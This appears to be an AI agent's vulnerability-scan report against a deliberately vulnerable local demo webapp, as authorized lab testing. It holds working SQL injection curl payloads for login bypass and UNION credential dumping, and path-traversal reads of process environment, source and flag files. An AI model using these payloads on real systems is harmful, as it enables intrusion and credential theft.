# disc2-web - Vulnerability discovery, second wave

**Target (only in-scope asset):** `http://127.0.0.1:18080`
**Scope boundary:** 127.0.0.1:18080 only. No other host/port touched.
**Agent role:** webscanner (vulnerability discovery contractor, second wave)
**Sandbox root:** `./work/disc2-web`
**Structured output:** `./work/disc2-web/scans/`
**Date of testing:** 2026-12-14 (UTC)

## 0. Scope and rules of engagement actually observed

* Read-only / non-persistent requests only. **Zero POST requests were sent to `/comment`.**
  No row was inserted, no file was written, no other state-changing request was issued.
* No brute-force: the only password ever submitted was `admin/admin`, taken verbatim from
  the disclosed source (1 request). All other payloads were SQL syntax, not credential guesses.
* No `findings.Verify` / `findings.Retest` called (reproducer-only).
* Capability used: `network.Connect` scoped to 127.0.0.1 (pre-granted).

## 1. New candidate findings (this wave)

| ID | Severity | CVSS | Class | Endpoint | Title |
|---|---|---|---|---|---|
| `fnd_b72f64c8` | high | 9.1 | sqli | `POST /login` | SQL injection in POST /login (username and password) enables authentication bypass and plaintext credential disclosure |
| `fnd_5bc79984` | high | 7.5 | hardcoded_credentials | `POST /login` | Hardcoded plaintext default credentials (admin/admin, alice/wonderland) seeded by the application |
| `fnd_e3a972cf` | medium | 6.1 | xss | `POST /comment` | Stored XSS: comment body is rendered unescaped on the index page (source-confirmed, write not executed) |
| `fnd_73041ca3` | low | 3.7 | information_disclosure | `GET /download` | Absolute filesystem path disclosure in /download error messages (leaks /app/files deployment root) |

All four are in `candidate` status, confidence `unverified`, proof basis `static_unexecuted` -
verification and retest are the reproducer's responsibility.

### fnd_b72f64c8 - SQL injection in `POST /login` (auth bypass + credential dump)

`handle_login()` interpolates **both** `username` and `password` into a raw SQL string and
echoes the resulting row as `Welcome, <username> (<role>)`, which makes it a perfect oracle.

```
# baseline
curl -sS -i -X POST --data-urlencode 'username=admin' --data-urlencode 'password=wrongpassword' \
  http://127.0.0.1:18080/login
-> 200, "<p>Invalid credentials.</p>"

# bypass via username
curl -sS -i -X POST --data-urlencode "username=' OR '1'='1' --" --data-urlencode 'password=x' \
  http://127.0.0.1:18080/login
-> 200, "<p>Welcome, admin (admin).</p>"

# bypass via password (second, independent injection point)
curl -sS -i -X POST --data-urlencode 'username=alice' --data-urlencode "password=' OR '1'='1" \
  http://127.0.0.1:18080/login
-> 200, "<p>Welcome, admin (admin).</p>"

# error-based confirmation
curl -sS -i -X POST --data-urlencode "username=admin'" --data-urlencode 'password=x' \
  http://127.0.0.1:18080/login
-> 500, SQL error: unrecognized token (the x' token)

# UNION extraction of every plaintext credential
curl -sS -i -X POST \
  --data-urlencode "username=' OR 1=0 UNION SELECT 1,(SELECT group_concat(username||':'||password||':'||role) FROM users),'x' --" \
  --data-urlencode 'password=x' http://127.0.0.1:18080/login
-> 200, "<p>Welcome, admin:admin:admin,alice:wonderland:user (x).</p>"
```

Severity rationale: unauthenticated, one request, gives admin identity plus full plaintext
credential disclosure (C:H/I:H). **Caveat recorded as counterevidence:** the application
issues no session cookie and enforces no authorization on any route, so the bypass does not
unlock protected functionality - the demonstrable impact is the credential oracle itself.

### fnd_5bc79984 - Hardcoded plaintext default credentials

`init_db()` seeds `(1,'admin','admin','admin')` and `(2,'alice','wonderland','user')` and the
`users.password` column stores/compares plaintext. `admin/admin` authenticates in one request
(`ev-login-default-cred-admin.txt`). Both pairs were also dumped via the SQL injections.

### fnd_e3a972cf - Stored XSS in comment body (source-confirmed, NOT dynamically validated)

Sink in `handle_index()`: `f"<li><strong>{html.escape(row['author'])}</strong>: {row['body']}</li>"`
- `author` is escaped, `body` is not, and `/` is served as `text/html; charset=utf-8`.
Storage path `POST /comment` uses a parameterised INSERT of the verbatim body with no auth and
no CSRF token. **Not tested**: data writes were prohibited. Evidence is source + the observed
rendering context of `/`. Left for the reproducer with an explicit write authorization.

### fnd_73041ca3 - Absolute path disclosure in `/download` error

`GET /download?file=..%2F..%2Fnonexistent-probe-xyz.txt` -> 404

```
Cannot read ../../nonexistent-probe-xyz.txt: [Errno 2] No such file or directory:
'/app/files/../../nonexistent-probe-xyz.txt'
```

Leaks `BASE_DIR=/app` and `FILES_DIR=/app/files` in an ordinary 404, advertising the traversal.

## 2. Source / config facts discovered (via the read-only `/download` traversal)

| Item | Value | How obtained |
|---|---|---|
| Server process | `python /app/server.py` | `/download?file=/proc/self/cmdline` |
| Application source | `/app/server.py`, 9910 bytes, **read in full** | `/download?file=/app/server.py` |
| Deployment root | `BASE_DIR = /app`, `FILES_DIR = /app/files` | source + 404 error message |
| Database | `DB_PATH = /tmp/app.db` (SQLite; tables `users`, `notes`, `secrets`, `comments`) | source + `sqlite_master` dump via `/search` SQLi |
| Objective file | `FLAG_PATH = /tmp/flag.txt` | source + `/download?file=/tmp/flag.txt` |
| Secret | `DEMO_FLAG=EXOCOMP{webapp_path_traversal}` - in process env, in `/tmp/flag.txt`, and in the `secrets` table | `/download?file=/proc/self/environ`, `/download?file=/tmp/flag.txt`, `/search` UNION |
| Environment | `HOSTNAME=exocomp-demo-vulnerable-webapp`, `container=podman`, `PYTHON_VERSION=3.12.13`, `HOME=/nonexistent`, `PYTHONDONTWRITEBYTECODE=1`, `PYTHONUNBUFFERED=1` | `/download?file=/proc/self/environ` |
| Hardcoded credentials | `admin/admin` (role admin), `alice/wonderland` (role user), plaintext | `init_db()` in source |
| "Hidden note" | `notes` table: `#1 Welcome - This is a demo note.`, `#2 TODO - Find the hidden flag.` | `/search` enumeration + source |
| Listening socket | `ThreadingHTTPServer(("0.0.0.0", 8000), Handler)` (port-mapped to 18080 here) | source |
| Sessions / cookies | **None.** No `Set-Cookie`, no token, no authorization check on any route | source + response headers |
| Full route table | `GET`: `/healthz`, `/`, `/search`, `/download`, `/ping` - `POST`: `/login`, `/comment` | source, confirmed live |
| Dependencies | CPython 3.12 stdlib only (`http.server`, `sqlite3`, `subprocess`, `html`, `urllib.parse`, `os`). No third-party packages | source imports |

**Source excerpts** (the exact vulnerable lines) are captured in
`./work/disc2-web/scans/ev-source-excerpts.md`; the complete file is
`./work/disc2-web/scans/dl-server.py.txt`.

## 3. Evidence bound to existing (wave-1) findings

Evidence was attached to the already-verified wave-1 findings; no severity or status was changed.

* `fnd_269dca93` (path traversal) - traversal proven to reach the app's **own source**
  (`/app/server.py`), `/proc/self/cmdline`, `/proc/self/environ` (leaks `DEMO_FLAG`) and
  `/tmp/flag.txt`. This upgrades the finding from "reads /etc/passwd" to "reads application
  source + application secrets".
* `fnd_0240baab` (`/search` SQLi) - proven to be **not only error-based**: `UNION SELECT`
  extracts the whole `users` table (plaintext passwords), the `secrets` table (the flag) and
  the `sqlite_master` schema.

## 4. Negative results (no finding raised)

| Check | Result |
|---|---|
| Reflected XSS - `/search` | `q` is never echoed; only DB rows, and those are `html.escape()`d |
| Reflected XSS - `/login` | Echoed username/role pass through `html.escape()`: marker `RSXMARKER123` came back as `&lt;b&gt;RSXMARKER123` |
| Reflected XSS - `/ping` | Output reflected raw but `Content-Type: text/plain` (and no HTML sink) - not renderable as HTML in a modern browser |
| Open redirect | No user-controlled redirect anywhere; the only redirect is the hardcoded `Location: /` |
| Host-header injection | `Host: evil.example.com` returns an identical 1188-byte page; Host is never reflected and no absolute URL is generated |
| Hidden / undocumented endpoints | None. `/admin /flag /robots.txt /server.py /config /debug /notes /.env` -> all 404; the route table in the source is complete |
| HTTP methods | Only GET and POST implemented. `OPTIONS`, `TRACE`, `HEAD` -> 501 stdlib error page. `GET /login` -> 404, `GET /comment` -> 404, `POST /search` -> 404 |
| `/healthz` exposure | Unauthenticated but returns only `ok` + newline; no version, metrics or dependency info |
| SQLi in other params | `/download?file=` (path), `/ping?host=` (shell), `/healthz` (no params) - no other SQL sink exists; `/login` and `/search` are the only two |
| CVE applicability (vulnx) | No applicable CVE. `-p cpython -s critical,high` -> 0 results; `"http.server"` -> only Oracle WebLogic CVEs; `-p python` -> all Pillow (not installed); `-p sqlite` -> DB-file-level bugs, unreachable here. All defects are application-level code flaws. |
| Stored XSS via a GET route | None; `/comment` has no `do_GET` handler, so no write was reachable without a POST (which the RoE forbids) |
| Authorization gaps | None testable: no session/token exists on any route, so there is no privilege boundary to cross (see limitations) |

## 5. Limitations / unknowns

1. **Stored XSS is unverified dynamically.** `fnd_e3a972cf` rests on source review plus the
   observed rendering context of `/`. Confirming it requires one authorized
   `POST /comment`, which the human declined.
2. **No filesystem write, no code execution proof.** Command injection on `/ping` was not
   re-tested (already verified by the reproducer in wave 1); traversal was kept strictly to
   reads. `/proc/self/cwd` and directory listings cannot be obtained with `open()`, so the
   full `/app` and `/app/files` contents were not enumerated (no directory listing capability).
3. **`/tmp/app.db` was not downloaded as a blob**; the DB was read through the `/search` and
   `/login` injections and through the disclosed schema instead (equivalent information,
   fewer bytes on the wire).
4. **ffuf could not be executed** in this sandbox (exits with an error and no output, both with
   `./work/...` and `work/...` output paths). Endpoint probing was done with a single
   multi-URL `curl` invocation against a targeted 19-entry wordlist
   (`./work/disc2-web/wordlist-endpoints.txt`) plus the complete route table from the source.
   Nothing was concluded from the ffuf failure itself.
5. **No authenticated state exists to test.** Because the app issues no session, there is no
   privilege boundary to cross, so "authorization gap" testing beyond the login oracle was not
   possible - this is a property of the target, not a gap in coverage.
6. **Sandbox argument rewriting:** arguments containing a path separator are path-resolved by
   the sandbox (observed on `--data-urlencode` payloads containing a closing HTML tag), so
   some payloads were URL-encoded in the request line instead. No conclusion was drawn from
   the two mangled requests; both were repeated successfully.
7. TLS was not tested (there is no TLS listener - already recorded as `fnd_35d21755`).

## 6. Asset and coverage bookkeeping

* 6 assets added: `ast_2875a62f` (`download?file=/app/server.py`), `ast_e8dabcc0`
  (`download?file=/proc/self/environ`), `ast_fc50be21` (`download?file=/tmp/flag.txt`),
  `ast_b1b995e9` (`POST /login` SQLi endpoint), `ast_3d08aadb` (`admin:admin` credential),
  `ast_6415271e` (`alice:wonderland` credential).
* Coverage after this wave: 40 assets, all in scope; 38 tested (the 2 untested items are the
  `technology: SQLite (inferred)` marker and the `alice:wonderland` credential, which was
  deliberately not exercised as a login).
* 16 facts recorded by this agent (`source: Anya Scansen`): 9 observations, 5 negative
  results, 1 constraint, 1 tooling. The store also holds facts from the recon and reproducer
  agents (61 facts total).
* 4 new candidate findings added; 4 evidence items bound to `fnd_269dca93` and 2 to
  `fnd_0240baab` (no status/severity changes to wave-1 findings).

## 7. Output files

| Path | Content |
|---|---|
| `./work/disc2-web/summary.md` | this summary |
| `./work/disc2-web/scans/disc2-report.md` | generated findings report (all 14 findings) |
| `./work/disc2-web/scans/finding-fnd_b72f64c8-login-sqli.json` | exported finding JSON (login SQLi) |
| `./work/disc2-web/scans/finding-fnd_5bc79984-hardcoded-credentials.json` | exported finding JSON (hardcoded credentials) |
| `./work/disc2-web/scans/finding-fnd_e3a972cf-stored-xss-comment.json` | exported finding JSON (stored XSS) |
| `./work/disc2-web/scans/finding-fnd_73041ca3-path-disclosure.json` | exported finding JSON (path disclosure) |
| `./work/disc2-web/scans/dl-server.py.txt` | full `/app/server.py` source (9910 bytes) |
| `./work/disc2-web/scans/ev-source-excerpts.md` | annotated vulnerable source excerpts + route/config map |
| `./work/disc2-web/scans/ev-login-baseline.txt` | baseline failed login response |
| `./work/disc2-web/scans/ev-login-sqli-bypass.txt` | `' OR '1'='1' --` bypass response |
| `./work/disc2-web/scans/ev-login-sqli-credential-dump.txt` | UNION dump of all plaintext credentials |
| `./work/disc2-web/scans/ev-login-default-cred-admin.txt` | `admin/admin` default credential response |
| `./work/disc2-web/scans/ev-search-sqli-union-flag.txt` | `/search` UNION extraction of `secrets` (flag) |
| `./work/disc2-web/scans/ev-search-sqli-schema.sqlite.txt` | `/search` `sqlite_master` schema dump |
| `./work/disc2-web/scans/ev-environ-flag.txt` | `/proc/self/environ` (leaks `DEMO_FLAG`, `DB_PATH`, `FLAG_PATH`) |
| `./work/disc2-web/scans/ev-cmdline-source-path.txt` | `/proc/self/cmdline` (`python /app/server.py`) |
| `./work/disc2-web/scans/ev-flag-file.txt` | `/tmp/flag.txt` |
| `./work/disc2-web/scans/ev-download-error-path-disclosure.txt` | 404 path disclosure |
| `./work/disc2-web/scans/ev-stored-xss-source-sink.txt` | stored-XSS sink/storage analysis (no write performed) |
| `./work/disc2-web/scans/disc2-vulnx-cve-mapping.md` | vulnx CVE mapping results |
| `./work/disc2-web/wordlist-endpoints.txt` | 19-entry targeted endpoint wordlist used for the curl probe |

